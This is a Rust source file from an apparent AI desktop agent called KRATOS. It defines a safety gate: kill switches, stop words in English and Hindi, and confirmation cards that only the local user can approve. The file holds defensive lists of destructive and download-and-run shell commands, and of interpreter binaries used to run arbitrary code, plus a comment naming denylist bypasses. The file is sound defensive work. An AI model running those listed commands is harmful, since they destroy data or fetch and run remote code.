//! Hardware safety brakes shared by the HUD, the model loop and the MCP server.
//!
//! The gate never contains platform code. Platform hooks call
//! [`SafetyGate::on_physical_activity`] and [`SafetyGate::on_escape`], while the
//! HUD is the only caller allowed to approve a pending confirmation.

use crate::gate::{self, Hold, Risk, Verdict};
use crate::types::{Action, ConfirmView};
use serde::{Deserialize, Serialize};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant};
use uuid::Uuid;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SafetyMode {
    Idle,
    Running,
    PausedPhysical,
    AwaitingConfirmation,
    Stopped,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PendingConfirmation {
    pub id: String,
    pub summary: String,
    pub reason: String,
    pub action: Action,
    #[serde(skip)]
    pub created: Option<Instant>,
}

impl PendingConfirmation {
    pub fn view(&self) -> ConfirmView {
        ConfirmView { id: self.id.clone(), summary: self.summary.clone(), reason: self.reason.clone() }
    }
}

/// Opaque receipt proving a local hardware-gated confirmation occurred.
#[derive(Debug, Clone)]
pub struct ConfirmTicket {
    pub id: String,
    action: Action,
}

impl ConfirmTicket {
    /// The exact action the local user confirmed. The app executes only this.
    pub fn action(&self) -> &Action {
        &self.action
    }
}

struct Inner {
    mode: SafetyMode,
    pending: Option<PendingConfirmation>,
    last_esc: Option<Instant>,
    /// Ids of the last cards that were turned down (not expired or replaced).
    declined: std::collections::VecDeque<String>,
}

pub struct SafetyGate {
    inner: Mutex<Inner>,
    pub deadband_px: f32,
    pub double_esc_window: Duration,
    pub confirm_ttl: Duration,
    /// Incremented on every run/pause/stop so stale model turns can be fenced.
    epoch: AtomicU64,
    /// Optional hook invoked synchronously when the kill switch fires. It must
    /// only do lock-free work (release inputs via a pre-armed platform handle).
    kill_armed: AtomicBool,
    last_kill_ms: AtomicU64,
    /// Autopilot ([`crate::autopilot`]): off at every start, memory only.
    autopilot: AtomicBool,
    /// Until when (ms) the hand that just approved a card may still be moving.
    grace_until_ms: AtomicU64,
    /// Until when (ms) text from outside (a page, a mail) may steer the task.
    untrusted_until_ms: AtomicU64,
    /// Told about every hard stop, whoever pulled it.
    stop_hook: OnceLock<Box<dyn Fn() + Send + Sync>>,
}

/// How long the approving key or button may take to come up again.
const APPROVAL_GRACE_MS: u64 = 1_500;
/// How long outside text keeps Autopilot from skipping a hold.
const UNTRUSTED_MS: u64 = 90_000;

impl Default for SafetyGate {
    fn default() -> Self {
        Self::new(24.0, Duration::from_millis(420), Duration::from_secs(30))
    }
}

impl SafetyGate {
    pub fn new(deadband_px: f32, double_esc_window: Duration, confirm_ttl: Duration) -> Self {
        Self {
            inner: Mutex::new(Inner { mode: SafetyMode::Idle, pending: None, last_esc: None, declined: Default::default() }),
            deadband_px,
            double_esc_window,
            confirm_ttl,
            epoch: AtomicU64::new(1),
            kill_armed: AtomicBool::new(false),
            last_kill_ms: AtomicU64::new(0),
            autopilot: AtomicBool::new(false),
            grace_until_ms: AtomicU64::new(0),
            untrusted_until_ms: AtomicU64::new(0),
            stop_hook: OnceLock::new(),
        }
    }

    /// Run `hook` on every hard stop (the app latches the other KRATOS
    /// processes with it). It must not block. The first hook stays.
    pub fn on_hard_stop(&self, hook: impl Fn() + Send + Sync + 'static) {
        let _ = self.stop_hook.set(Box::new(hook));
    }

    /// The task just read a web page, a mail or another text somebody else
    /// wrote: for a while no hold is skipped, whatever that text asks for.
    pub fn note_untrusted(&self) {
        self.untrusted_until_ms.store(now_ms() + UNTRUSTED_MS, Ordering::SeqCst);
    }

    pub fn read_untrusted(&self) -> bool {
        now_ms() < self.untrusted_until_ms.load(Ordering::SeqCst)
    }

    /// The approving hand is still on the key or button: its movement is no takeover.
    pub fn in_approval_grace(&self) -> bool {
        now_ms() < self.grace_until_ms.load(Ordering::SeqCst)
    }

    /// The approving key or button came up.
    pub fn end_approval_grace(&self) {
        self.grace_until_ms.store(0, Ordering::SeqCst);
    }

    /// Autopilot is on (see [`crate::autopilot`]).
    pub fn autopilot(&self) -> bool {
        self.autopilot.load(Ordering::SeqCst)
    }

    /// Switch Autopilot. Callers turn it on only after the local hold
    /// (the settings tool files that confirmation); off is always allowed.
    /// Returns the previous state.
    pub fn set_autopilot(&self, on: bool) -> bool {
        self.autopilot.swap(on, Ordering::SeqCst)
    }

    pub fn epoch(&self) -> u64 {
        self.epoch.load(Ordering::SeqCst)
    }

    pub fn mode(&self) -> SafetyMode {
        self.inner.lock().map(|g| g.mode).unwrap_or(SafetyMode::Stopped)
    }

    pub fn pending(&self) -> Option<PendingConfirmation> {
        let g = self.inner.lock().ok()?;
        let pending = g.pending.clone()?;
        if pending.created.is_some_and(|t| t.elapsed() > self.confirm_ttl) {
            return None;
        }
        Some(pending)
    }

    pub fn pending_view(&self) -> Option<ConfirmView> {
        self.pending().map(|p| p.view())
    }

    /// Start or resume an autonomous run. A pending destructive confirmation is
    /// never cleared by resume; only an explicit local confirmation or cancel.
    /// Neither is the hard stop ([`SafetyGate::clear_stop_locally`]).
    pub fn resume(&self) -> bool {
        let mut g = match self.inner.lock() {
            Ok(g) => g,
            Err(_) => return false,
        };
        if g.pending.is_some() || g.mode == SafetyMode::Stopped {
            return false;
        }
        g.mode = SafetyMode::Running;
        self.epoch.fetch_add(1, Ordering::SeqCst);
        true
    }

    /// Begin an autonomous run (agent tool loop). Refused while the hard stop
    /// is latched or a confirmation is pending. Returns the run's epoch, which
    /// the caller compares against [`SafetyGate::epoch`] between steps: any
    /// change (pause, stop, new confirmation) fences the rest of the run.
    pub fn begin_run(&self) -> Option<u64> {
        let mut g = self.inner.lock().ok()?;
        if g.mode == SafetyMode::Stopped {
            return None;
        }
        // A pending confirmation stays pending (and confirmable) while new
        // directives run; it only ever executes through `confirm_local`.
        g.mode = SafetyMode::Running;
        g.last_esc = None;
        Some(self.epoch.fetch_add(1, Ordering::SeqCst) + 1)
    }

    /// Finish an autonomous run. A latched stop is left untouched; otherwise
    /// the gate returns to idle, or to awaiting-confirmation if a prompt is
    /// still open.
    pub fn end_run(&self) {
        if let Ok(mut g) = self.inner.lock() {
            if matches!(g.mode, SafetyMode::Running | SafetyMode::PausedPhysical | SafetyMode::AwaitingConfirmation) {
                g.mode = if g.pending.is_some() { SafetyMode::AwaitingConfirmation } else { SafetyMode::Idle };
            }
        }
    }

    /// True while a run may keep executing steps started at `epoch`.
    pub fn run_allowed(&self, epoch: u64) -> bool {
        self.epoch() == epoch && self.mode() == SafetyMode::Running
    }

    /// Local resume from the hard stop. Unlike [`SafetyGate::resume`] it
    /// returns the gate to idle instead of starting a run.
    pub fn clear_stop_locally(&self) -> bool {
        let Ok(mut g) = self.inner.lock() else { return false };
        if g.mode == SafetyMode::Stopped {
            g.mode = SafetyMode::Idle;
            g.last_esc = None;
            drop(g);
            self.epoch.fetch_add(1, Ordering::SeqCst);
            self.kill_armed.store(false, Ordering::SeqCst);
            return true;
        }
        false
    }

    pub fn on_physical_activity(&self) -> bool {
        let mut g = match self.inner.lock() {
            Ok(g) => g,
            Err(_) => return false,
        };
        if g.mode == SafetyMode::Running {
            g.mode = SafetyMode::PausedPhysical;
            g.last_esc = None;
            self.epoch.fetch_add(1, Ordering::SeqCst);
            self.kill_armed.store(true, Ordering::SeqCst);
            self.last_kill_ms.store(now_ms(), Ordering::SeqCst);
            return true;
        }
        false
    }

    /// Feed a physical Escape key-down. Two presses inside the window stop the
    /// session. Returns true when the kill switch fired.
    pub fn on_escape(&self, now: Instant) -> bool {
        let mut g = match self.inner.lock() {
            Ok(g) => g,
            Err(_) => return false,
        };
        let double = g.last_esc.is_some_and(|t| now.duration_since(t) <= self.double_esc_window);
        g.last_esc = Some(now);
        if double && matches!(g.mode, SafetyMode::Running | SafetyMode::PausedPhysical | SafetyMode::AwaitingConfirmation) {
            g.mode = SafetyMode::Stopped;
            g.pending = None;
            self.autopilot.store(false, Ordering::SeqCst);
            self.epoch.fetch_add(1, Ordering::SeqCst);
            self.kill_armed.store(true, Ordering::SeqCst);
            self.last_kill_ms.store(now_ms(), Ordering::SeqCst);
            drop(g);
            self.tell_stopped();
            return true;
        }
        false
    }

    fn tell_stopped(&self) {
        if let Some(hook) = self.stop_hook.get() {
            hook();
        }
    }

    /// Hard stop. All held inputs must be released by the caller/backend.
    pub fn hard_stop(&self) {
        if let Ok(mut g) = self.inner.lock() {
            g.mode = SafetyMode::Stopped;
            g.pending = None;
            g.last_esc = None;
        }
        // A hard stop also drops Autopilot: it must be re-armed locally.
        self.autopilot.store(false, Ordering::SeqCst);
        self.epoch.fetch_add(1, Ordering::SeqCst);
        self.kill_armed.store(true, Ordering::SeqCst);
        self.last_kill_ms.store(now_ms(), Ordering::SeqCst);
        self.tell_stopped();
    }

    /// Record that held input is now clear after a kill.
    pub fn acknowledge_kill_handled(&self) {
        self.kill_armed.store(false, Ordering::SeqCst);
    }

    pub fn kill_armed(&self) -> bool {
        self.kill_armed.load(Ordering::SeqCst)
    }

    pub fn last_kill_ms(&self) -> u64 {
        self.last_kill_ms.load(Ordering::SeqCst)
    }

    /// Request a local confirmation. This replaces any earlier pending prompt.
    /// `None` while the hard stop is latched: a card filed by a tool that was
    /// still running must not lift it.
    pub fn request_confirmation(&self, action: Action, reason: impl Into<String>) -> Option<ConfirmView> {
        let pending = PendingConfirmation {
            id: Uuid::new_v4().to_string(),
            // The card never truncates silently and never renders bidi or
            // zero-width tricks, whoever built the summary.
            summary: display_for_confirmation(&action.summary(), 600),
            reason: reason.into(),
            action,
            created: Some(Instant::now()),
        };
        let view = pending.view();
        let mut g = self.inner.lock().ok()?;
        if g.mode == SafetyMode::Stopped {
            return None;
        }
        g.pending = Some(pending);
        g.mode = SafetyMode::AwaitingConfirmation;
        drop(g);
        self.epoch.fetch_add(1, Ordering::SeqCst);
        Some(view)
    }

    /// Local-only approval. MCP intentionally has no tool that reaches this.
    pub fn confirm_local(&self, id: &str) -> Option<ConfirmTicket> {
        let mut g = self.inner.lock().ok()?;
        let pending = g.pending.as_ref()?;
        if pending.id != id || pending.created.is_some_and(|t| t.elapsed() > self.confirm_ttl) {
            return None;
        }
        let pending = g.pending.take()?;
        g.mode = SafetyMode::Running;
        self.grace_until_ms.store(now_ms() + APPROVAL_GRACE_MS, Ordering::SeqCst);
        self.epoch.fetch_add(1, Ordering::SeqCst);
        Some(ConfirmTicket { id: pending.id, action: pending.action })
    }

    /// Soft stop ("stop", "cancel", "bas"): fence whatever run is in flight
    /// (its next `run_allowed` check fails) and return the gate to idle
    /// without latching. A pending confirmation is withdrawn too. A latched
    /// hard stop is left untouched. Returns the new epoch.
    pub fn cancel_run(&self) -> u64 {
        if let Ok(mut g) = self.inner.lock() {
            if g.mode != SafetyMode::Stopped {
                g.mode = SafetyMode::Idle;
                g.pending = None;
                g.last_esc = None;
            }
        }
        self.epoch.fetch_add(1, Ordering::SeqCst) + 1
    }

    /// Local-only cancellation. Returns true if a confirmation was pending.
    pub fn cancel_local(&self, id: Option<&str>) -> bool {
        let Ok(mut g) = self.inner.lock() else { return false };
        let matches = match (&g.pending, id) {
            (Some(p), Some(id)) => p.id == id,
            (Some(_), None) => true,
            _ => false,
        };
        if matches || id.is_none() {
            if let Some(p) = g.pending.take() {
                if g.declined.len() == 16 {
                    g.declined.pop_front();
                }
                g.declined.push_back(p.id);
            }
            if g.mode == SafetyMode::AwaitingConfirmation {
                g.mode = SafetyMode::Idle;
            }
        }
        matches
    }

    /// True when card `id` was turned down here, rather than expired or replaced.
    pub fn declined(&self, id: &str) -> bool {
        self.inner.lock().is_ok_and(|g| g.declined.iter().any(|d| d == id))
    }

    /// Expire a stale confirmation prompt if its TTL elapsed.
    pub fn reap_expired(&self) -> bool {
        let Ok(mut g) = self.inner.lock() else { return false };
        let expired = g.pending.as_ref().is_some_and(|p| p.created.is_some_and(|t| t.elapsed() > self.confirm_ttl));
        if expired {
            g.pending = None;
            if g.mode == SafetyMode::AwaitingConfirmation {
                g.mode = SafetyMode::Idle;
            }
            return true;
        }
        false
    }
}

fn now_ms() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as u64).unwrap_or(0)
}

/// What a spoken or typed safety word asks for.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum StopWord {
    /// Cancel everything in flight (turn, speech, tool calls) without latching.
    Soft,
    /// Latch the hard stop (only a local resume clears it).
    Hard,
}

/// Lower-case words of `text` with punctuation removed and a leading wake
/// word dropped ("Kratos, stop!" → ["stop"]).
fn stop_words_of(text: &str) -> Vec<String> {
    let lowered = text.to_lowercase().replace(['’', '‘'], "'");
    let mut words: Vec<String> = lowered
        .split(|c: char| c.is_whitespace() || matches!(c, ',' | '.' | '!' | '?' | ';' | ':' | '"' | '…' | '-' | '—' | '।' | '॥'))
        .filter(|w| !w.is_empty())
        .map(str::to_string)
        .collect();
    while words.first().is_some_and(|w| {
        matches!(
            w.as_str(),
            "hey"
                | "ok"
                | "okay"
                | "kratos"
                | "cratos"
                | "jarvis"
                | "please"
                | "no"
                | "arre"
                | "arey"
                | "क्रेटोस"
                | "क्रैटोस"
                | "जार्विस"
                | "अरे"
                | "नहीं"
                | "प्लीज"
                | "प्लीज़"
        )
    }) {
        words.remove(0);
    }
    words
}

/// Objects that make "stop …" / "cancel …" an ordinary command handled by a
/// capability ("stop the music", "cancel the shutdown", "cancel my timer").
const STOP_OBJECTS: &[&str] = &[
    "music",
    "playback",
    "song",
    "track",
    "video",
    "media",
    "shutdown",
    "restart",
    "reboot",
    "timer",
    "timers",
    "reminder",
    "reminders",
    "alarm",
    "alarms",
    "meeting",
    "recording",
    "sharing",
    "download",
    "downloads",
    "sentry",
    "monitoring",
    "watching",
    "focus",
    "pomodoro",
    "overdrive",
    "macro",
    "subscription",
    "order",
    "print",
    "printing",
    "sync",
    "update",
    "updates",
];

/// Words after a stop word that leave it a stop word ("stop it, please").
const BARE_TAIL: &[&str] = &[
    "it",
    "now",
    "please",
    "stop",
    "halt",
    "cancel",
    "enough",
    "talking",
    "speaking",
    "right",
    "away",
    "immediately",
    "kratos",
    "jarvis",
    "sir",
    "ruko",
    "ruk",
    "bas",
    "karo",
    "yaar",
    "everything",
];

/// Small words people put in front of a stop word ("oh no, wait, just stop").
const STOP_LEAD: &[&str] = &[
    "wait",
    "just",
    "oh",
    "uh",
    "um",
    "ah",
    "now",
    "actually",
    "hold",
    "on",
    "and",
    "so",
    "no",
    "ok",
    "okay",
    "hey",
    "please",
    "kratos",
    "jarvis",
    "arre",
    "arey",
    "whoa",
    "nahi",
    "nahin",
    "yaar",
    "ab",
    "अब",
    "नहीं",
    "अरे",
    "यार",
];

/// Longer lead-ins; only a bare stop word counts after one ("can you stop").
const STOP_ASKS: &[&str] = &[
    "can you ",
    "could you ",
    "will you ",
    "would you ",
    "i said ",
    "you can ",
    "you should ",
    "you need to ",
    "i want you to ",
    "i need you to ",
];

/// Fixed phrases that latch the hard stop.
const HARD_PHRASES: &[&str] = &[
    "halt",
    "abort",
    "freeze",
    "kill switch",
    "emergency stop",
    "stop everything",
    "stand down",
    "cancel everything",
    "abort mission",
    "सब बंद करो",
    "सब कुछ बंद करो",
    "सब रोको",
    "सब कुछ रोको",
    "इमरजेंसी स्टॉप",
];

/// KRATOS's own work, the PC under its hands, or a protest.
fn is_own_work(word: &str) -> bool {
    const OWN: &str =
        "you you're your yourself it no not don't dont wrong wait doing task tasks mission action actions operation operations \
                       work job step steps plan request command commands script everything anything automation agent autopilot process \
                       processes program system computer pc screen mouse cursor keyboard hands window deletion delete copy move email mail \
                       message send upload install installation run search scan click clicks";
    OWN.split_whitespace().any(|w| w == word)
}

/// Things KRATOS is never in the middle of doing itself: stopping or
/// cancelling one of these is a request. Everything it does not know ("stop
/// the payment", "cancel the transfer") may be its own work and stays a stop.
const FOREIGN_OBJECTS: &str = "row rows column columns pane panes merge rebase server servers container containers docker flight flights \
     appointment appointments class classes membership subscription meeting meetings timer timers pomodoro reminder reminders alarm alarms \
     music song playlist podcast movie shutdown restart reboot";

/// What the stop word is about: the last word of its first noun phrase
/// ("cancel my 3 pm meeting with Rahul" → "meeting").
fn stopped_thing<'a>(rest: &[&'a str]) -> Option<&'a str> {
    const ENDS: &[&str] = &[
        "to", "for", "on", "in", "at", "of", "from", "with", "by", "and", "or", "then", "that", "which", "before", "after", "until", "if",
        "when", "please", "now", "right", "today", "tomorrow", "tonight", "sir", "kratos",
    ];
    rest.iter().copied().skip(1).take_while(|w| !ENDS.contains(w)).last()
}

/// Whether the stop word is only the verb of an ordinary request: "stop
/// Spotify", "cancel my flight to Delhi", "freeze the top row". Narrow on
/// purpose: a sentence that may speak of what KRATOS is doing stays a stop.
fn names_a_request(words: &[String]) -> bool {
    const FILLER: &[&str] = &["the", "my", "our", "this", "that", "a", "an", "all", "please", "now", "right", "sir", "kratos"];
    const PLAYERS: &[&str] = &["spotify", "youtube", "netflix", "vlc", "teams", "zoom", "discord", "steam"];
    const SECOND: &str = "what what's when where who how why is are open play show tell find search start set send call remind close";
    const HINGLISH_ENDS: &[&str] = &["do", "karo", "kholo", "chalao", "bajao", "batao", "dikhao", "lagao"];
    let Some((first, rest)) = words.split_first() else { return false };
    let rest: Vec<&str> = rest.iter().map(String::as_str).collect();
    let in_list = |list: &str, w: &str| list.split_whitespace().any(|l| l == w);
    let objects: Vec<&str> = rest.iter().copied().filter(|w| !FILLER.contains(w) && *w != first.as_str()).collect();
    let Some(object) = objects.first() else { return false };
    let own = rest.iter().any(|w| is_own_work(w));
    let foreign = matches!(rest[0], "the" | "my" | "our")
        && stopped_thing(&rest).is_some_and(|thing| in_list(FOREIGN_OBJECTS, thing) || PLAYERS.contains(&thing));
    match first.as_str() {
        "halt" | "abort" | "freeze" => !own && foreign,
        "stop" | "cancel" => !own && (foreign || (objects.len() == 1 && PLAYERS.contains(object))),
        // "enough about that, what's on tomorrow?"
        "enough" => rest[0] == "about" && rest.iter().skip(2).any(|w| in_list(SECOND, w)),
        // "bas" is also "just": "bas youtube chala do"
        "bas" => {
            rest.len() > 2
                && rest.last().is_some_and(|w| HINGLISH_ENDS.contains(w))
                && !rest
                    .iter()
                    .any(|w| matches!(*w, "band" | "kar" | "ho" | "ab" | "abhi" | "ruk" | "ruko" | "roko" | "mat" | "rehne" | "bas"))
        }
        _ => false,
    }
}

/// A new request that starts with a stop word ("stop the dev server"). It is
/// no safety stop, but a turn still running ends before it. Known side
/// commands ("stop the music", "cancel my timer") leave that turn alone.
pub fn stop_starts_a_request(text: &str) -> bool {
    let words = stop_words_of(text);
    names_a_request(&words) && !words.iter().any(|w| STOP_OBJECTS.contains(&w.as_str()))
}

/// Classify a safety word (English and Hindi/Hinglish), case-insensitive and
/// whole-word: the utterance starts with one, or a few small words lead up to
/// it ("oh no, wait, stop!"). Used on typed input and on final transcripts,
/// always before any model sees the text. Words that are still arriving go
/// through [`stop_partial`].
pub fn stop_command(text: &str) -> Option<StopWord> {
    let words = stop_words_of(text);
    if let Some(word) = classify_stop(&words) {
        return Some(word);
    }
    // "are ruko": also the English "are", so nothing but the stop word may follow
    if let Some((last, before)) = words.split_last().filter(|(_, before)| (1..=5).contains(&before.len())) {
        let breath = |w: &String| STOP_LEAD.contains(&w.as_str()) || matches!(w.as_str(), "are" | "stop");
        if matches!(last.as_str(), "stop" | "ruko" | "ruk" | "रुको" | "रुकिए" | "स्टॉप") && before.iter().all(breath)
        {
            return Some(StopWord::Soft);
        }
    }
    let lead = words.iter().take_while(|w| STOP_LEAD.contains(&w.as_str())).count();
    let mut rest = words[lead..].to_vec();
    let joined = rest.join(" ");
    let ask = STOP_ASKS.iter().find(|a| joined.starts_with(**a));
    if let Some(ask) = ask {
        rest.drain(..ask.split_whitespace().count());
    }
    // "just enough", "ok bass boost": not a stop
    let excluded = rest.first().is_none_or(|w| matches!(w.as_str(), "enough" | "bass"));
    if excluded || rest.len() > 6 || (lead == 0 && ask.is_none()) {
        return None;
    }
    if ask.is_some() && !rest[1..].iter().all(|w| BARE_TAIL.contains(&w.as_str())) {
        return None;
    }
    classify_stop(&rest)
}

/// [`stop_command`] for a transcript that is still arriving. `true` = the
/// words are settled, act now; `false` = the next words may turn them into an
/// ordinary command ("stop" … "the music"), so wait a moment first.
pub fn stop_partial(text: &str) -> Option<(StopWord, bool)> {
    let word = stop_command(text)?;
    if text.trim_end().ends_with(['.', '!', '?', '।']) {
        return Some((word, true));
    }
    let words = stop_words_of(text);
    let joined = words.join(" ");
    if HARD_PHRASES.contains(&joined.as_str()) && words.len() > 1 {
        return Some((word, true));
    }
    let open = words.iter().position(|w| matches!(w.as_str(), "stop" | "stopp" | "cancel" | "freeze" | "abort"));
    let settled = open.is_none_or(|at| {
        let tail = &words[at + 1..];
        !tail.is_empty() && tail.iter().all(|w| BARE_TAIL.contains(&w.as_str()))
    });
    Some((word, settled))
}

fn classify_stop(words: &[String]) -> Option<StopWord> {
    let first = words.first()?.as_str();
    let joined = words.join(" ");
    if names_a_request(words) {
        return None;
    }
    if HARD_PHRASES.contains(&joined.as_str()) {
        return Some(StopWord::Hard);
    }
    // "stop the music", "cancel my timer": a capability, not a safety word.
    let object = words
        .iter()
        .skip(1)
        .find(|w| !matches!(w.as_str(), "the" | "my" | "this" | "that" | "a" | "all"))
        .is_some_and(|w| STOP_OBJECTS.contains(&w.as_str()));
    // The latch needs the word alone, repeated, or said about whatever is going on
    // ("abort it now"): "abort the upload" stops the work without latching and
    // "freeze the top row" is an ordinary request.
    if matches!(first, "halt" | "abort" | "freeze") {
        // KRATOS's own work and the hands it works with ("abort the task", "freeze what you are doing")
        const ABOUT_THIS: &str =
            "all this that the abort freeze what whatever you you're are doing task tasks mission mouse cursor keyboard hands";
        let about_this = |w: &String| BARE_TAIL.contains(&w.as_str()) || ABOUT_THIS.split(' ').any(|a| a == w);
        // money on its way out is worth the latch too ("abort the transfer")
        const MONEY: &[&str] = &["payment", "payments", "transfer", "transfers", "transaction", "purchase", "checkout"];
        let money = words[1..].iter().any(|w| MONEY.contains(&w.as_str()));
        if words[1..].iter().all(about_this) || money || (first == "halt" && !object) {
            return Some(StopWord::Hard);
        }
        return (!object && (first != "freeze" || words[1..].iter().any(|w| is_own_work(w)))).then_some(StopWord::Soft);
    }
    // Hindi as the recogniser writes it. "बस" is also a bus, so it counts only alone or as "बस करो".
    const DEVANAGARI_FIRST: &[&str] = &["रुको", "रुक", "रुकिए", "रुकिये", "रूको", "रोको", "रोकिए", "ठहरो", "स्टॉप", "कैंसल", "कैंसिल"];
    const DEVANAGARI_WHOLE: &[&str] =
        &["बस", "बस बस", "बस करो", "बस कर", "बस कीजिए", "बंद करो", "बन्द करो", "बंद कर", "बंद कीजिए", "चुप", "चुप रहो", "रहने दो"];
    if DEVANAGARI_FIRST.contains(&first) || DEVANAGARI_WHOLE.contains(&joined.as_str()) {
        return Some(StopWord::Soft);
    }
    let soft_first = matches!(first, "stop" | "cancel" | "enough" | "ruko" | "ruk" | "rukho" | "rukiye" | "bas" | "bass" | "stopp");
    if !soft_first {
        return matches!(joined.as_str(), "that's enough" | "that is enough" | "shut up" | "be quiet" | "quiet" | "band karo" | "bas karo")
            .then_some(StopWord::Soft);
    }
    if matches!(first, "stop" | "cancel") && object {
        return None;
    }
    // "bass boost", "cancel culture"-style false friends are not commands KRATOS takes.
    if first == "bass" && words.len() > 1 && !matches!(words[1].as_str(), "karo" | "kar" | "bass") {
        return None;
    }
    Some(StopWord::Soft)
}

/// Why an action must wait for the local confirmation, judged without knowing
/// which window it lands in. [`crate::gate::judge`] is the full decision.
pub fn destructive_reason(action: &Action) -> Option<String> {
    match gate::judge(action, &gate::Scene::unknown(crate::autopilot::current())) {
        gate::Verdict::Free => None,
        gate::Verdict::Confirm(hold) => Some(hold.reason),
        gate::Verdict::Refused(why) => Some(why),
    }
}

/// Launches, shell commands, file changes and window closing: the actions
/// whose verdict does not depend on what is on screen.
pub(crate) fn judge_launch_and_files(action: &Action) -> Verdict {
    let hold = |risk: Risk, reason: String| Verdict::Confirm(Hold { risk, reason });
    match action {
        // A denylist is not a boundary (`irm … | iex`, `rd /s`, `pwsh -e`,
        // `certutil -urlcache`, `mshta` all pass it): every shell command is
        // confirmed locally; the denylist only sharpens the reason text.
        Action::Shell { command, .. } => hold(
            Risk::Command,
            shell_destructive_reason(command).unwrap_or_else(|| "Shell commands always run behind a local confirmation.".into()),
        ),
        Action::FileDelete { path, permanent: true } => {
            hold(Risk::PermanentDeletion, format!("Permanent deletion of {path} requires confirmation because deletion is irreversible."))
        }
        Action::FileDelete { path, .. } => hold(Risk::Reversible, format!("Moving {path} to the trash takes it out of its folder.")),
        Action::FileMove { from, to } => hold(Risk::Reversible, format!("Moving {from} to {to} changes user files.")),
        Action::CloseWindow { title } => hold(Risk::Reversible, format!("Closing \"{title}\" may discard unsaved work.")),
        Action::OpenApp { app, args } if looks_like_executable_payload(app) || launches_interpreter(app, args) => {
            hold(Risk::Command, "Launching an unrecognized executable, script or command interpreter requires local confirmation.".into())
        }
        _ => Verdict::Free,
    }
}

fn shell_destructive_reason(command: &str) -> Option<String> {
    let c = command.to_ascii_lowercase();
    let needles = [
        "rm -rf",
        "rm -fr",
        "rmdir /s",
        "del /f",
        "del /q",
        "remove-item",
        "format ",
        "diskpart",
        "reg delete",
        "reg add",
        "shutdown",
        "restart-computer",
        "stop-computer",
        "git push --force",
        "git push -f",
        "git reset --hard",
        "cipher /w",
        "takeown",
        "icacls",
        "bcdedit",
        "vssadmin",
        "> /dev/",
        "mkfs",
        "dd if=",
        "taskkill /f",
        "sc delete",
        "net user",
        "curl |",
        "wget |",
        "invoke-expression",
        "iex(",
        "powershell -enc",
        "bitsadmin",
        "schtasks /create",
    ];
    needles.iter().find(|n| c.contains(**n)).map(|n| format!("Command contains \"{n}\", which can destroy data or change system security."))
}

/// File types that execute code when opened through the shell.
const EXECUTABLE_EXTS: &[&str] = &[
    ".exe",
    ".com",
    ".scr",
    ".pif",
    ".bat",
    ".cmd",
    ".ps1",
    ".psm1",
    ".vbs",
    ".vbe",
    ".js",
    ".jse",
    ".wsf",
    ".wsh",
    ".hta",
    ".msi",
    ".msp",
    ".msix",
    ".appx",
    ".appinstaller",
    ".lnk",
    ".url",
    ".cpl",
    ".reg",
    ".jar",
    ".scf",
    ".inf",
    ".msc",
    ".application",
    ".appref-ms",
    ".settingcontent-ms",
    ".library-ms",
    ".search-ms",
    ".iso",
    ".img",
    ".vhd",
    ".vhdx",
    ".xll",
    ".chm",
];

pub(crate) fn looks_like_executable_payload(app: &str) -> bool {
    let a = app.trim().trim_matches('"').to_ascii_lowercase();
    if a.contains("powershell -enc") || a.contains("cmd /c") || a.contains("http://") || a.contains("https://") || a.starts_with("\\\\") {
        return true;
    }
    EXECUTABLE_EXTS.iter().any(|e| a.ends_with(e)) && !under_install_root(&a)
}

/// Programs installed for all users (Program Files, Windows, per-user
/// Programs, WindowsApps) may launch by path without a card; anything else
/// (Downloads, Temp, Desktop, removable drives) may not.
fn under_install_root(lower_path: &str) -> bool {
    let p = lower_path.replace('/', "\\");
    if p.contains("..") || !p.contains('\\') {
        return false;
    }
    let mut roots: Vec<String> =
        ["ProgramFiles", "ProgramFiles(x86)", "ProgramW6432", "SystemRoot"].iter().filter_map(|v| std::env::var(v).ok()).collect();
    if let Ok(local) = std::env::var("LOCALAPPDATA") {
        roots.push(format!("{local}\\Programs"));
        roots.push(format!("{local}\\Microsoft\\WindowsApps"));
    }
    roots.iter().map(|r| r.to_ascii_lowercase()).any(|r| !r.is_empty() && p.starts_with(&format!("{}\\", r.trim_end_matches('\\'))))
}

/// Command interpreters and living-off-the-land binaries launched with
/// arguments run arbitrary code (`powershell -c …`, `mshta http://…`).
fn launches_interpreter(app: &str, args: &[String]) -> bool {
    !args.iter().all(|a| a.trim().is_empty()) && is_interpreter(app)
}

/// `app` names a program that runs whatever its arguments say.
pub(crate) fn is_interpreter(app: &str) -> bool {
    let lower = app.trim().trim_matches('"').replace('/', "\\").to_ascii_lowercase();
    let name = lower.rsplit('\\').next().unwrap_or(&lower).trim_end_matches(".exe");
    matches!(
        name,
        "cmd"
            | "powershell"
            | "pwsh"
            | "powershell_ise"
            | "wscript"
            | "cscript"
            | "mshta"
            | "rundll32"
            | "regsvr32"
            | "msiexec"
            | "certutil"
            | "bitsadmin"
            | "wmic"
            | "schtasks"
            | "reg"
            | "sc"
            | "netsh"
            | "bash"
            | "wsl"
            | "python"
            | "pythonw"
            | "py"
            | "node"
            | "deno"
            | "java"
            | "javaw"
            | "msbuild"
            | "installutil"
            | "regasm"
            | "regsvcs"
            | "forfiles"
            | "conhost"
            | "explorer"
            | "curl"
            | "wget"
            | "ftp"
            | "hh"
            | "cmstp"
            | "msdt"
            | "pcalua"
            | "scriptrunner"
            | "wt"
            | "git"
            | "ssh"
    )
}

/// Text for a confirmation card that cannot hide anything: whitespace runs
/// and control characters collapse to one space, bidi overrides and
/// zero-width characters are dropped, and an over-long value keeps its head
/// *and* its tail (where a payload would be padded to) with the hidden count.
pub fn display_for_confirmation(text: &str, max: usize) -> String {
    let max = max.max(16);
    let mut flat = String::with_capacity(text.len());
    let mut last_space = true;
    for ch in text.chars() {
        if matches!(ch, '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2069}' | '\u{FEFF}' | '\u{00AD}') {
            continue;
        }
        let ch = if ch.is_whitespace() || ch.is_control() { ' ' } else { ch };
        if ch == ' ' {
            if last_space {
                continue;
            }
            last_space = true;
        } else {
            last_space = false;
        }
        flat.push(ch);
    }
    let flat = flat.trim_end();
    let n = flat.chars().count();
    if n <= max {
